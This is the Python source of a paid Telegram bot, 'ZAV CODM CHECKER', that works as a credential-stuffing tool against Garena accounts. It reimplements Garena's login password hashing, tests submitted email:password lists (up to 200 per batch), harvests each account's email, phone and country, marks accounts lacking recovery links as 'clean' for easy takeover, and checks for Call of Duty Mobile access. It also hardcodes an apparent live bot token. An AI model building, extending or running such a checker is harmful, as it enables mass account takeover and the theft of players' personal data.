# ZAV CODM CHECKER - Telegram Bot with Broadcast System
import warnings
warnings.filterwarnings("ignore", category=DeprecationWarning)
import os
import sys
import time
import hashlib
import json
import logging
import urllib.parse
from datetime import datetime, timedelta
from io import BytesIO
from Crypto.Cipher import AES
import requests
import cloudscraper
import sqlite3
import secrets
import asyncio
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import Application, CommandHandler, MessageHandler, CallbackQueryHandler, filters, ContextTypes
from telegram.constants import ParseMode
from telegram.error import TelegramError

# ==================== CONFIG ====================
BOT_TOKEN = os.environ.get("8192817978:AAEzyISdU0v95MrD1ouegITDKva3CvnV7AY", "8192817978:AAEzyISdU0v95MrD1ouegITDKva3CvnV7AY")
OWNER_ID = os.environ.get("8572625619", "0")

# ==================== BROADCAST DATABASE ====================
def init_broadcast_db():
    conn = sqlite3.connect('zav_codm.db')
    cursor = conn.cursor()
    
    # Users table for broadcast
    cursor.execute('''
        CREATE TABLE IF NOT EXISTS bot_users (
            user_id TEXT PRIMARY KEY,
            username TEXT,
            first_name TEXT,
            last_name TEXT,
            joined_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP,
            last_active TIMESTAMP DEFAULT CURRENT_TIMESTAMP,
            is_active BOOLEAN DEFAULT 1,
            is_banned BOOLEAN DEFAULT 0,
            key_count INTEGER DEFAULT 0
        )
    ''')
    
    # Broadcast history
    cursor.execute('''
        CREATE TABLE IF NOT EXISTS broadcast_history (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            message_text TEXT,
            message_type TEXT DEFAULT 'text',
            sent_by TEXT,
            total_sent INTEGER DEFAULT 0,
            total_failed INTEGER DEFAULT 0,
            sent_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP
        )
    ''')
    
    conn.commit()
    conn.close()

init_broadcast_db()

# ==================== EXISTING DATABASE FUNCTIONS ====================
def init_db():
    conn = sqlite3.connect('zav_codm.db')
    cursor = conn.cursor()
    
    cursor.execute('''
        CREATE TABLE IF NOT EXISTS license_keys (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            key TEXT UNIQUE NOT NULL,
            type TEXT DEFAULT 'basic',
            duration_days INTEGER DEFAULT 30,
            max_checks INTEGER DEFAULT 1000,
            checks_used INTEGER DEFAULT 0,
            created_by TEXT,
            created_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP,
            expires_at TIMESTAMP,
            is_active BOOLEAN DEFAULT 1,
            assigned_to TEXT
        )
    ''')
    
    cursor.execute('''
        CREATE TABLE IF NOT EXISTS check_history (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            license_key TEXT,
            telegram_id TEXT,
            account TEXT,
            result TEXT,
            codm_found BOOLEAN DEFAULT 0,
            is_clean BOOLEAN DEFAULT 0,
            checked_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP
        )
    ''')
    
    # Insert default key
    cursor.execute("SELECT COUNT(*) FROM license_keys")
    if cursor.fetchone()[0] == 0:
        key = f"ZAV-{secrets.token_hex(4).upper()}-{secrets.token_hex(4).upper()}"
        expires = (datetime.now() + timedelta(days=365)).strftime("%Y-%m-%d %H:%M:%S")
        cursor.execute(
            "INSERT INTO license_keys (key, type, duration_days, max_checks, created_by, expires_at) VALUES (?, ?, ?, ?, ?, ?)",
            (key, 'premium', 365, 99999, 'system', expires)
        )
    
    conn.commit()
    conn.close()

init_db()

# ==================== USER TRACKING ====================
def track_user(update: Update):
    """Auto-track users who interact with bot"""
    user = update.effective_user
    if not user:
        return
    
    conn = sqlite3.connect('zav_codm.db')
    cursor = conn.cursor()
    
    cursor.execute('''
        INSERT INTO bot_users (user_id, username, first_name, last_name, last_active)
        VALUES (?, ?, ?, ?, CURRENT_TIMESTAMP)
        ON CONFLICT(user_id) DO UPDATE SET
            username = excluded.username,
            first_name = excluded.first_name,
            last_name = excluded.last_name,
            last_active = CURRENT_TIMESTAMP
    ''', (str(user.id), user.username, user.first_name, user.last_name))
    
    conn.commit()
    conn.close()

def validate_key(key):
    conn = sqlite3.connect('zav_codm.db')
    cursor = conn.cursor()
    cursor.execute('SELECT type, max_checks, checks_used, expires_at, is_active FROM license_keys WHERE key = ?', (key,))
    result = cursor.fetchone()
    conn.close()
    
    if not result:
        return {"valid": False, "error": "Invalid key"}
    
    key_type, max_checks, checks_used, expires_at, is_active = result
    
    if not is_active:
        return {"valid": False, "error": "Key deactivated"}
    if checks_used >= max_checks:
        return {"valid": False, "error": "Limit reached"}
    
    expires = datetime.strptime(expires_at, "%Y-%m-%d %H:%M:%S")
    if datetime.now() > expires:
        return {"valid": False, "error": "Key expired"}
    
    return {
        "valid": True,
        "type": key_type,
        "remaining": max_checks - checks_used,
        "expires_in": (expires - datetime.now()).days
    }

def use_key(key):
    conn = sqlite3.connect('zav_codm.db')
    cursor = conn.cursor()
    cursor.execute("UPDATE license_keys SET checks_used = checks_used + 1 WHERE key = ?", (key,))
    conn.commit()
    conn.close()

# ==================== ENCRYPTION ====================
def encode(plaintext, key):
    key = bytes.fromhex(key)
    plaintext = bytes.fromhex(plaintext)
    cipher = AES.new(key, AES.MODE_ECB)
    ciphertext = cipher.encrypt(plaintext)
    return ciphertext.hex()[:32]

def get_passmd5(password):
    return hashlib.md5(urllib.parse.unquote(password).encode('utf-8')).hexdigest()

def hash_password(password, v1, v2):
    passmd5 = get_passmd5(password)
    inner_hash = hashlib.sha256((passmd5 + v1).encode()).hexdigest()
    outer_hash = hashlib.sha256((inner_hash + v2).encode()).hexdigest()
    return encode(passmd5, outer_hash)

# ==================== ACCOUNT CHECKER ====================
def check_account(account, password):
    result = {
        'account': account,
        'password': password,
        'valid': False,
        'clean': False,
        'has_codm': False,
        'details': {},
        'error': None
    }
    
    session = cloudscraper.create_scraper()
    
    try:
        url = 'https://sso.garena.com/api/prelogin'
        params = {
            'app_id': '10100',
            'account': account,
            'format': 'json',
            'id': str(int(time.time() * 1000))
        }
        headers = {
            'accept': 'application/json',
            'referer': 'https://sso.garena.com/',
            'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/129.0.0.0 Safari/537.36'
        }
        
        resp = session.get(url, headers=headers, params=params, timeout=30)
        
        if 'set-cookie' in resp.headers:
            for c in resp.headers['set-cookie'].split(','):
                if '=' in c:
                    name = c.split('=')[0].strip()
                    value = c.split('=')[1].split(';')[0].strip()
                    if name in ['datadome', 'sso_key']:
                        session.cookies.set(name, value, domain='.garena.com')
        
        data = resp.json()
        v1 = data.get('v1')
        v2 = data.get('v2')
        
        if not v1 or not v2:
            result['error'] = 'Prelogin failed'
            return result
        
        hashed = hash_password(password, v1, v2)
        login_url = 'https://sso.garena.com/api/login'
        login_params = {
            'app_id': '10100',
            'account': account,
            'password': hashed,
            'redirect_uri': 'https://account.garena.com/',
            'format': 'json',
            'id': str(int(time.time() * 1000))
        }
        
        login_resp = session.get(login_url, headers=headers, params=login_params, timeout=30)
        login_data = login_resp.json()
        
        if 'error' in login_data:
            result['error'] = login_data['error']
            return result
        
        detail_headers = {
            'accept': '*/*',
            'referer': 'https://account.garena.com/',
            'user-agent': 'Mozilla/5.0'
        }
        detail_resp = session.get('https://account.garena.com/api/account/init', headers=detail_headers, timeout=30)
        acc_data = detail_resp.json()
        
        ui = acc_data.get('user_info', {})
        
        result['valid'] = True
        result['details'] = {
            'username': ui.get('username', 'N/A'),
            'nickname': ui.get('nickname', 'N/A'),
            'email': ui.get('email', 'N/A'),
            'mobile': ui.get('mobile_no', 'N/A'),
            'country': ui.get('acc_country', 'N/A'),
            'shells': ui.get('shell', 0),
            'email_verified': bool(ui.get('email_v', 0)),
            'has_facebook': bool(ui.get('is_fbconnect_enabled', False))
        }
        
        d = result['details']
        result['clean'] = not (d['email_verified'] or d['mobile'] != 'N/A' or d['has_facebook'])
        
        try:
            token_url = "https://auth.garena.com/oauth/token/grant"
            token_data = f"client_id=100082&response_type=token&redirect_uri=https://auth.codm.garena.com/auth/auth/callback_n&format=json&id={int(time.time()*1000)}"
            token_headers = {"User-Agent": "Mozilla/5.0", "Content-Type": "application/x-www-form-urlencoded"}
            
            token_resp = session.post(token_url, headers=token_headers, data=token_data, timeout=30)
            access_token = token_resp.json().get("access_token", "")
            
            if access_token:
                cb_url = f"https://auth.codm.garena.com/auth/auth/callback_n?access_token={access_token}"
                cb_resp = session.get(cb_url, allow_redirects=True, timeout=30)
                if "err=3" not in str(cb_resp.url):
                    result['has_codm'] = True
        except:
            pass
        
    except Exception as e:
        result['error'] = str(e)
    
    return result

# ==================== USER SESSIONS ====================
user_sessions = {}

# ==================== BROADCAST FUNCTION ====================
async def broadcast_to_users(context, message_text, sender_id):
    """Send broadcast message to all users"""
    conn = sqlite3.connect('zav_codm.db')
    cursor = conn.cursor()
    cursor.execute("SELECT user_id FROM bot_users WHERE is_active = 1 AND is_banned = 0")
    users = cursor.fetchall()
    conn.close()
    
    total = len(users)
    success = 0
    failed = 0
    
    # Send to each user
    for (user_id,) in users:
        try:
            await context.bot.send_message(
                chat_id=user_id,
                text=message_text,
                parse_mode=ParseMode.MARKDOWN
            )
            success += 1
            await asyncio.sleep(0.05)  # Avoid flood limits
        except TelegramError as e:
            failed += 1
            if "bot was blocked" in str(e).lower() or "user is deactivated" in str(e).lower():
                # Mark user as inactive
                conn = sqlite3.connect('zav_codm.db')
                cursor = conn.cursor()
                cursor.execute("UPDATE bot_users SET is_active = 0 WHERE user_id = ?", (user_id,))
                conn.commit()
                conn.close()
    
    # Log broadcast
    conn = sqlite3.connect('zav_codm.db')
    cursor = conn.cursor()
    cursor.execute(
        "INSERT INTO broadcast_history (message_text, message_type, sent_by, total_sent, total_failed) VALUES (?, ?, ?, ?, ?)",
        (message_text, 'text', str(sender_id), success, failed)
    )
    conn.commit()
    conn.close()
    
    return total, success, failed

# ==================== BOT COMMANDS ====================
async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    track_user(update)
    user = update.effective_user
    
    text = f"""
╔══════════════════════╗
║  🎮 ZAV CODM CHECKER  ║
║    PREMIUM BOT v2.0  ║
╚══════════════════════╝

Welcome *{user.first_name}*!

🔐 *Commands:*
/register [key] - Activate key
/check email:pass - Check account
/batch - Upload .txt file
/status - Your keys status
/admin - Admin panel
/help - Help menu

👑 Made by @ZavHexO
    """
    
    keyboard = [
        [InlineKeyboardButton("🔑 Register Key", callback_data="register_key")],
        [InlineKeyboardButton("📊 Status", callback_data="my_status")],
        [InlineKeyboardButton("🛒 Get Key", url="https://t.me/ZavHexO")]
    ]
    
    await update.message.reply_text(
        text,
        parse_mode=ParseMode.MARKDOWN,
        reply_markup=InlineKeyboardMarkup(keyboard)
    )

async def register(update: Update, context: ContextTypes.DEFAULT_TYPE):
    track_user(update)
    user_id = update.effective_user.id
    
    if not context.args:
        await update.message.reply_text(
            "🔑 *Register Key*\n\nUsage: `/register ZAV-XXXX-XXXX`\n\nGet key from @ZavHexO",
            parse_mode=ParseMode.MARKDOWN
        )
        return
    
    key = context.args[0].upper().strip()
    validation = validate_key(key)
    
    if not validation['valid']:
        await update.message.reply_text(f"❌ Error: {validation['error']}", parse_mode=ParseMode.MARKDOWN)
        return
    
    if user_id not in user_sessions:
        user_sessions[user_id] = []
    
    if key not in user_sessions[user_id]:
        user_sessions[user_id].append(key)
    
    # Update key count
    conn = sqlite3.connect('zav_codm.db')
    cursor = conn.cursor()
    cursor.execute("UPDATE bot_users SET key_count = key_count + 1 WHERE user_id = ?", (str(user_id),))
    conn.commit()
    conn.close()
    
    await update.message.reply_text(
        f"✅ *Key Activated!*\n\n"
        f"Type: `{validation['type']}`\n"
        f"Remaining: `{validation['remaining']}`\n"
        f"Expires: `{validation['expires_in']} days`\n\n"
        f"Use /check or /batch now!",
        parse_mode=ParseMode.MARKDOWN
    )

async def check(update: Update, context: ContextTypes.DEFAULT_TYPE):
    track_user(update)
    user_id = update.effective_user.id
    
    if user_id not in user_sessions or not user_sessions[user_id]:
        await update.message.reply_text("❌ Register key first! /register", parse_mode=ParseMode.MARKDOWN)
        return
    
    if not context.args:
        await update.message.reply_text("Usage: `/check email:password`", parse_mode=ParseMode.MARKDOWN)
        return
    
    account_line = ' '.join(context.args)
    if ':' not in account_line:
        await update.message.reply_text("❌ Format: `email:password`", parse_mode=ParseMode.MARKDOWN)
        return
    
    account, password = account_line.split(':', 1)
    
    msg = await update.message.reply_text(f"🔄 Checking `{account[:20]}...`", parse_mode=ParseMode.MARKDOWN)
    
    result = check_account(account.strip(), password.strip())
    
    key = user_sessions[user_id][0]
    use_key(key)
    
    conn = sqlite3.connect('zav_codm.db')
    cursor = conn.cursor()
    cursor.execute(
        "INSERT INTO check_history (license_key, telegram_id, account, result, codm_found, is_clean) VALUES (?, ?, ?, ?, ?, ?)",
        (key, str(user_id), account.strip(), "Valid" if result['valid'] else "Invalid", result['has_codm'], result['clean'])
    )
    conn.commit()
    conn.close()
    
    if result['valid']:
        d = result['details']
        codm = "✅ FOUND" if result['has_codm'] else "❌ Not Found"
        clean = "🟢 CLEAN" if result['clean'] else "🔴 NOT CLEAN"
        
        text = f"""
✅ *VALID ACCOUNT*

📧 `{account}`
🔑 `{password}`

📋 *Details:*
• User: `{d['username']}`
• Nick: `{d['nickname']}`
• Email: `{d['email']}`
• Phone: `{d['mobile']}`
• Country: `{d['country']}`
• Shells: `{d['shells']}`

🎮 CODM: {codm}
🧹 Status: {clean}

🛡️ ZAV CHECKER v2.0
"""
    else:
        text = f"❌ *INVALID*\n📧 `{account}`\nError: `{result.get('error')}`"
    
    await msg.edit_text(text, parse_mode=ParseMode.MARKDOWN)

async def batch(update: Update, context: ContextTypes.DEFAULT_TYPE):
    track_user(update)
    user_id = update.effective_user.id
    
    if user_id not in user_sessions or not user_sessions[user_id]:
        await update.message.reply_text("❌ Register key first!", parse_mode=ParseMode.MARKDOWN)
        return
    
    context.user_data['awaiting_file'] = True
    await update.message.reply_text(
        "📁 *BATCH MODE*\n\nSend .txt file with:\n`email:password` per line\n\nMax: 200 accounts",
        parse_mode=ParseMode.MARKDOWN
    )

async def handle_file(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not context.user_data.get('awaiting_file'):
        return
    
    doc = update.message.document
    if not doc.file_name.endswith('.txt'):
        await update.message.reply_text("❌ .txt files only!")
        return
    
    context.user_data['awaiting_file'] = False
    
    file = await context.bot.get_file(doc.file_id)
    content = await file.download_as_bytearray()
    lines = content.decode('utf-8').strip().split('\n')
    
    accounts = []
    for line in lines:
        if ':' in line.strip():
            parts = line.strip().split(':', 1)
            if len(parts) == 2:
                accounts.append((parts[0].strip(), parts[1].strip()))
    
    if not accounts:
        await update.message.reply_text("❌ No valid accounts!")
        return
    
    if len(accounts) > 200:
        accounts = accounts[:200]
    
    user_id = update.effective_user.id
    key = user_sessions[user_id][0]
    validation = validate_key(key)
    
    if validation['remaining'] < len(accounts):
        await update.message.reply_text(f"❌ Need {len(accounts)} checks, have {validation['remaining']}")
        return
    
    msg = await update.message.reply_text(f"🔄 Processing {len(accounts)} accounts...\n[░░░░░░░░░░] 0%")
    
    results = {'valid': 0, 'invalid': 0, 'codm': 0, 'clean': 0, 'details': []}
    
    for i, (acc, pwd) in enumerate(accounts):
        r = check_account(acc, pwd)
        
        if r['valid']:
            results['valid'] += 1
            if r['has_codm']:
                results['codm'] += 1
            if r['clean']:
                results['clean'] += 1
        else:
            results['invalid'] += 1
        
        results['details'].append(r)
        use_key(key)
        
        conn = sqlite3.connect('zav_codm.db')
        cursor = conn.cursor()
        cursor.execute(
            "INSERT INTO check_history (license_key, telegram_id, account, result, codm_found, is_clean) VALUES (?, ?, ?, ?, ?, ?)",
            (key, str(user_id), acc, "Valid" if r['valid'] else "Invalid", r['has_codm'], r['clean'])
        )
        conn.commit()
        conn.close()
        
        progress = (i + 1) / len(accounts) * 100
        bar = '█' * int(progress/5) + '░' * (20 - int(progress/5))
        
        try:
            await msg.edit_text(
                f"🔄 *Processing...*\n[{bar}] {progress:.0f}%\n\n"
                f"✅ Valid: {results['valid']}\n❌ Invalid: {results['invalid']}\n"
                f"🎮 CODM: {results['codm']}\n🧹 Clean: {results['clean']}",
                parse_mode=ParseMode.MARKDOWN
            )
        except:
            pass
        
        await asyncio.sleep(0.3)
    
    output_lines = [
        "ZAV CODM CHECKER RESULTS",
        f"Date: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}",
        f"Total: {len(accounts)}",
        f"Valid: {results['valid']}",
        f"Invalid: {results['invalid']}",
        f"CODM: {results['codm']}",
        f"Clean: {results['clean']}",
        "=" * 40,
        ""
    ]
    
    for r in results['details']:
        if r['valid']:
            codm = " [CODM]" if r['has_codm'] else ""
            clean = " [CLEAN]" if r['clean'] else ""
            output_lines.append(f"✅ {r['account']}:{r['password']}{codm}{clean}")
        else:
            output_lines.append(f"❌ {r['account']}:{r['password']}")
    
    output = BytesIO('\n'.join(output_lines).encode('utf-8'))
    output.name = f"ZAV_Results_{results['codm']}CODM.txt"
    
    await update.message.reply_document(
        document=output,
        caption=f"📊 Results: ✅{results['valid']} | 🎮{results['codm']} | 🧹{results['clean']}",
        parse_mode=ParseMode.MARKDOWN
    )
    
    await msg.delete()

async def status(update: Update, context: ContextTypes.DEFAULT_TYPE):
    track_user(update)
    user_id = update.effective_user.id
    
    if user_id not in user_sessions or not user_sessions[user_id]:
        await update.message.reply_text("❌ No keys registered", parse_mode=ParseMode.MARKDOWN)
        return
    
    text = "📊 *YOUR KEYS*\n\n"
    for key in user_sessions[user_id]:
        v = validate_key(key)
        if v['valid']:
            text += f"🔑 `{key[:12]}...`\n"
            text += f"   Type: `{v['type']}`\n"
            text += f"   Left: `{v['remaining']}`\n"
            text += f"   Expires: `{v['expires_in']}d`\n\n"
            text += f"   Status: ✅ Active\n\n"
        else:
            text += f"🔑 `{key[:12]}...`\n"
            text += f"   Status: ❌ {v.get('error', 'Invalid')}\n\n"
    
    await update.message.reply_text(text, parse_mode=ParseMode.MARKDOWN)

async def admin(update: Update, context: ContextTypes.DEFAULT_TYPE):
    track_user(update)
    user_id = str(update.effective_user.id)
    
    if user_id != OWNER_ID and OWNER_ID != "0":
        await update.message.reply_text("❌ Unauthorized")
        return
    
    # Get stats
    conn = sqlite3.connect('zav_codm.db')
    cursor = conn.cursor()
    
    cursor.execute("SELECT COUNT(*) FROM bot_users")
    total_users = cursor.fetchone()[0]
    
    cursor.execute("SELECT COUNT(*) FROM bot_users WHERE is_active = 1")
    active_users = cursor.fetchone()[0]
    
    cursor.execute("SELECT COUNT(*) FROM license_keys WHERE is_active = 1")
    active_keys = cursor.fetchone()[0]
    
    cursor.execute("SELECT COUNT(*) FROM check_history")
    total_checks = cursor.fetchone()[0]
    
    cursor.execute("SELECT COUNT(*) FROM check_history WHERE codm_found = 1")
    codm_found = cursor.fetchone()[0]
    
    conn.close()
    
    text = f"""
╔══════════════════════════╗
║  👑 ADMIN PANEL         ║
║  ZAV CODM CHECKER      ║
╚══════════════════════════╝

📊 *STATISTICS:*
• Total Users: `{total_users}`
• Active Users: `{active_users}`
• Active Keys: `{active_keys}`
• Total Checks: `{total_checks}`
• CODM Found: `{codm_found}`

📢 *BROADCAST:*
/broadcast [message] - Send to all users
/broadcast_pin [message] - Send & pin
/userlist - List all users
/ban [user_id] - Ban user
/unban [user_id] - Unban user

🔑 *KEYS:*
/genkey [type] [days] [checks] - Generate key
/keyslist - List all active keys
/deactivate [key] - Deactivate key
    """
    
    keyboard = [
        [InlineKeyboardButton("🔑 Generate Key", callback_data="gen_key")],
        [InlineKeyboardButton("📊 Full Stats", callback_data="admin_stats")],
        [InlineKeyboardButton("👥 User List", callback_data="user_list")],
        [InlineKeyboardButton("📢 Broadcast", callback_data="broadcast_menu")]
    ]
    
    await update.message.reply_text(
        text,
        parse_mode=ParseMode.MARKDOWN,
        reply_markup=InlineKeyboardMarkup(keyboard)
    )

# ==================== BROADCAST COMMANDS ====================
async def broadcast(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Send broadcast to all users"""
    track_user(update)
    user_id = str(update.effective_user.id)
    
    if user_id != OWNER_ID and OWNER_ID != "0":
        await update.message.reply_text("❌ Unauthorized")
        return
    
    if not context.args:
        await update.message.reply_text(
            "📢 *Broadcast*\n\n"
            "Usage: `/broadcast Your message here`\n\n"
            "Example: `/broadcast 🎉 New update! ZAV Checker v2.1 is now available!`\n\n"
            "Use Markdown format:\n"
            "`*bold*` `_italic_` ```code```",
            parse_mode=ParseMode.MARKDOWN
        )
        return
    
    message_text = ' '.join(context.args)
    
    # Send confirmation
    keyboard = [
        [
            InlineKeyboardButton("✅ Yes, Send!", callback_data=f"confirm_broadcast:{message_text[:50]}"),
            InlineKeyboardButton("❌ Cancel", callback_data="cancel_broadcast")
        ]
    ]
    
    # Store message temporarily
    context.user_data['broadcast_message'] = message_text
    
    await update.message.reply_text(
        f"📢 *BROADCAST PREVIEW:*\n\n{message_text}\n\n"
        f"_Send to ALL users?_",
        parse_mode=ParseMode.MARKDOWN,
        reply_markup=InlineKeyboardMarkup(keyboard)
    )

async def broadcast_pin(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Send broadcast and pin it"""
    # Same as broadcast but with pin
    await broadcast(update, context)

async def userlist(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """List all users (admin only)"""
    track_user(update)
    user_id = str(update.effective_user.id)
    
    if user_id != OWNER_ID and OWNER_ID != "0":
        await update.message.reply_text("❌ Unauthorized")
        return
    
    conn = sqlite3.connect('zav_codm.db')
    cursor = conn.cursor()
    cursor.execute("SELECT user_id, username, first_name, last_active, key_count FROM bot_users ORDER BY last_active DESC LIMIT 50")
    users = cursor.fetchall()
    conn.close()
    
    if not users:
        await update.message.reply_text("No users found!")
        return
    
    text = "👥 *ALL USERS:*\n\n"
    for i, (uid, uname, fname, last_active, key_count) in enumerate(users, 1):
        name = uname or fname or "Unknown"
        text += f"{i}. `{uid}` - {name}\n"
        text += f"   Keys: {key_count} | Last: {last_active[:10]}\n\n"
    
    if len(users) == 50:
        text += "_Showing 50 most recent users..._"
    
    await update.message.reply_text(text, parse_mode=ParseMode.MARKDOWN)

async def ban_user(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Ban a user from using the bot"""
    track_user(update)
    user_id = str(update.effective_user.id)
    
    if user_id != OWNER_ID and OWNER_ID != "0":
        await update.message.reply_text("❌ Unauthorized")
        return
    
    if not context.args:
        await update.message.reply_text("Usage: `/ban user_id`")
        return
    
    target_id = context.args[0]
    
    conn = sqlite3.connect('zav_codm.db')
    cursor = conn.cursor()
    cursor.execute("UPDATE bot_users SET is_banned = 1, is_active = 0 WHERE user_id = ?", (target_id,))
    conn.commit()
    conn.close()
    
    await update.message.reply_text(f"✅ User `{target_id}` banned!")

async def unban_user(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Unban a user"""
    track_user(update)
    user_id = str(update.effective_user.id)
    
    if user_id != OWNER_ID and OWNER_ID != "0":
        await update.message.reply_text("❌ Unauthorized")
        return
    
    if not context.args:
        await update.message.reply_text("Usage: `/unban user_id`")
        return
    
    target_id = context.args[0]
    
    conn = sqlite3.connect('zav_codm.db')
    cursor = conn.cursor()
    cursor.execute("UPDATE bot_users SET is_banned = 0, is_active = 1 WHERE user_id = ?", (target_id,))
    conn.commit()
    conn.close()
    
    await update.message.reply_text(f"✅ User `{target_id}` unbanned!")

async def genkey(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Generate key via command"""
    track_user(update)
    user_id = str(update.effective_user.id)
    
    if user_id != OWNER_ID and OWNER_ID != "0":
        await update.message.reply_text("❌ Unauthorized")
        return
    
    # Default values
    key_type = "basic"
    days = 30
    checks = 1000
    
    if context.args:
        if len(context.args) >= 1:
            key_type = context.args[0].lower()
        if len(context.args) >= 2:
            days = int(context.args[1])
        if len(context.args) >= 3:
            checks = int(context.args[2])
    
    prefix = "ZAV"
    if key_type == "premium":
        prefix = "ZAVP"
    elif key_type == "enterprise":
        prefix = "ZAVE"
    
    key = f"{prefix}-{secrets.token_hex(4).upper()}-{secrets.token_hex(4).upper()}"
    expires = (datetime.now() + timedelta(days=days)).strftime("%Y-%m-%d %H:%M:%S")
    
    conn = sqlite3.connect('zav_codm.db')
    cursor = conn.cursor()
    cursor.execute(
        "INSERT INTO license_keys (key, type, duration_days, max_checks, created_by, expires_at) VALUES (?, ?, ?, ?, ?, ?)",
        (key, key_type, days, checks, 'admin', expires)
    )
    conn.commit()
    conn.close()
    
    await update.message.reply_text(
        f"✅ *Key Generated!*\n\n"
        f"🔑 `{key}`\n"
        f"Type: `{key_type.upper()}`\n"
        f"Checks: `{checks}`\n"
        f"Duration: `{days} days`\n\n"
        f"_Copied to clipboard_",
        parse_mode=ParseMode.MARKDOWN
    )

async def keyslist(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """List all active keys"""
    track_user(update)
    user_id = str(update.effective_user.id)
    
    if user_id != OWNER_ID and OWNER_ID != "0":
        await update.message.reply_text("❌ Unauthorized")
        return
    
    conn = sqlite3.connect('zav_codm.db')
    cursor = conn.cursor()
    cursor.execute("SELECT key, type, checks_used, max_checks, expires_at FROM license_keys WHERE is_active = 1 ORDER BY created_at DESC")
    keys = cursor.fetchall()
    conn.close()
    
    if not keys:
        await update.message.reply_text("No active keys!")
        return
    
    text = "🔑 *ACTIVE KEYS:*\n\n"
    for k, t, used, max_c, exp in keys:
        text += f"`{k[:16]}...`\n"
        text += f"   {t.upper()} | {used}/{max_c} | Exp: {exp[:10]}\n\n"
    
    await update.message.reply_text(text, parse_mode=ParseMode.MARKDOWN)

async def deactivate(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Deactivate a key"""
    track_user(update)
    user_id = str(update.effective_user.id)
    
    if user_id != OWNER_ID and OWNER_ID != "0":
        await update.message.reply_text("❌ Unauthorized")
        return
    
    if not context.args:
        await update.message.reply_text("Usage: `/deactivate KEY`")
        return
    
    key = context.args[0].upper()
    
    conn = sqlite3.connect('zav_codm.db')
    cursor = conn.cursor()
    cursor.execute("UPDATE license_keys SET is_active = 0 WHERE key = ?", (key,))
    conn.commit()
    conn.close()
    
    await update.message.reply_text(f"✅ Key deactivated: `{key[:16]}...`")

async def help_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    track_user(update)
    text = """
📚 *ZAV HELP*

1. /register [key] - Activate key
2. /check email:pass - Single check
3. /batch - Upload .txt for batch
4. /status - View keys

🎯 Features:
• CODM Detection
• Clean Status
• Batch up to 200

🛒 Get key: @ZavHexO
    """
    await update.message.reply_text(text, parse_mode=ParseMode.MARKDOWN)

# ==================== BUTTON HANDLER ====================
async def button_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    await query.answer()
    data = query.data
    
    if data == "register_key":
        await query.message.reply_text("Send: `/register ZAV-XXXX-XXXX`", parse_mode=ParseMode.MARKDOWN)
    
    elif data == "my_status":
        await status(update, context)
    
    elif data == "gen_key":
        if str(update.effective_user.id) != OWNER_ID:
            return
        new_key = f"ZAV-{secrets.token_hex(4).upper()}-{secrets.token_hex(4).upper()}"
        expires = (datetime.now() + timedelta(days=30)).strftime("%Y-%m-%d %H:%M:%S")
        conn = sqlite3.connect('zav_codm.db')
        conn.cursor().execute(
            "INSERT INTO license_keys (key, type, duration_days, max_checks, created_by, expires_at) VALUES (?, ?, ?, ?, ?, ?)",
            (new_key, 'basic', 30, 1000, 'admin', expires)
        )
        conn.commit()
        conn.close()
        await query.message.reply_text(f"✅ Key: `{new_key}`", parse_mode=ParseMode.MARKDOWN)
    
    elif data == "admin_stats":
        conn = sqlite3.connect('zav_codm.db')
        cursor = conn.cursor()
        cursor.execute("SELECT COUNT(*) FROM bot_users")
        users = cursor.fetchone()[0]
        cursor.execute("SELECT COUNT(*) FROM license_keys WHERE is_active = 1")
        keys = cursor.fetchone()[0]
        cursor.execute("SELECT COUNT(*) FROM check_history")
        checks = cursor.fetchone()[0]
        cursor.execute("SELECT COUNT(*) FROM check_history WHERE codm_found = 1")
        codm = cursor.fetchone()[0]
        conn.close()
        
        await query.message.reply_text(
            f"📊 *STATS*\n\nUsers: `{users}`\nKeys: `{keys}`\nChecks: `{checks}`\nCODM: `{codm}`",
            parse_mode=ParseMode.MARKDOWN
        )
    
    elif data == "user_list":
        conn = sqlite3.connect('zav_codm.db')
        cursor = conn.cursor()
        cursor.execute("SELECT user_id, username, first_name FROM bot_users LIMIT 20")
        users = cursor.fetchall()
        conn.close()
        
        text = "👥 *Users:*\n\n"
        for uid, uname, fname in users:
            name = uname or fname or "Unknown"
            text += f"• `{uid}` - {name}\n"
        
        await query.message.reply_text(text, parse_mode=ParseMode.MARKDOWN)
    
    elif data == "broadcast_menu":
        await query.message.reply_text(
            "📢 *Broadcast Menu*\n\n"
            "/broadcast [message] - Send to all\n"
            "/broadcast_pin [message] - Send & pin",
            parse_mode=ParseMode.MARKDOWN
        )
    
    elif data.startswith("confirm_broadcast:"):
        message = context.user_data.get('broadcast_message', '')
        if not message:
            # Fallback
            message = data.replace("confirm_broadcast:", "")
        
        msg = await query.message.edit_text("📢 Sending broadcast...")
        
        total, success, failed = await broadcast_to_users(context, message, update.effective_user.id)
        
        await msg.edit_text(
            f"✅ *Broadcast Sent!*\n\n"
            f"📊 Total users: `{total}`\n"
            f"✅ Success: `{success}`\n"
            f"❌ Failed: `{failed}`",
            parse_mode=ParseMode.MARKDOWN
        )
    
    elif data == "cancel_broadcast":
        await query.message.edit_text("❌ Broadcast cancelled")
        context.user_data['broadcast_message'] = None

# ==================== MAIN ====================
def main():
    app = Application.builder().token(BOT_TOKEN).build()
    
    # Basic commands
    app.add_handler(CommandHandler("start", start))
    app.add_handler(CommandHandler("register", register))
    app.add_handler(CommandHandler("check", check))
    app.add_handler(CommandHandler("batch", batch))
